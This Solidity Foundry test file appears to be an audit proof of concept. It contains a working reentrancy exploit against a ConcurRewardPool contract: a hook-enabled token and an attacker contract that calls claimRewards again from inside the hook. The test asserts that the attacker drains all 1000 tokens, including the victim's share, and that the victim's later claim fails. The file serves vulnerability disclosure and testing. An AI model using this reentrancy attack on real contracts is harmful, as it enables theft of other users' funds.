// SPDX-License-Identifier: MIT
pragma solidity ^0.8.11;
import "forge-std/Test.sol";
import "../contracts/ConcurRewardPool.sol";

interface IHookReceiver2 { function onTokenReceived(address token, uint256 amount) external; }

// ERC20 with an ERC777-style recipient hook
contract HookToken2 {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        if (to.code.length > 0) {
            try IHookReceiver2(to).onTokenReceived(address(this), a) {} catch {}
        }
        return true;
    }
}

contract Attacker2 is IHookReceiver2 {
    ConcurRewardPool pool; address token; uint256 depth;
    constructor(ConcurRewardPool p, address t) { pool = p; token = t; }
    function attack() external {
        address[] memory ts = new address[](1); ts[0] = token;
        pool.claimRewards(ts);
    }
    function onTokenReceived(address, uint256 amount) external {
        if (msg.sender != token || amount == 0) return;
        if (HookToken2(token).balanceOf(address(pool)) >= amount && depth < 50) {
            depth++;
            address[] memory ts = new address[](1); ts[0] = token;
            pool.claimRewards(ts);
        }
    }
}

contract Tip2Test is Test {
    function test_reentrancyDrainsPool() public {
        address notifier = address(0xBEEF);
        ConcurRewardPool pool = new ConcurRewardPool(notifier);
        HookToken2 tok = new HookToken2();
        tok.mint(address(pool), 1000 ether);
        Attacker2 atk = new Attacker2(pool, address(tok));
        address victim = address(0xA11CE);

        vm.startPrank(notifier);
        pool.pushReward(address(atk), address(tok), 100 ether);
        pool.pushReward(victim, address(tok), 900 ether);
        vm.stopPrank();

        atk.attack();
        assertEq(tok.balanceOf(address(atk)), 1000 ether, "attacker drained pool");
        assertEq(tok.balanceOf(address(pool)), 0);

        // victim can no longer claim
        address[] memory ts = new address[](1); ts[0] = address(tok);
        vm.prank(victim);
        vm.expectRevert();
        pool.claimRewards(ts);
    }
}
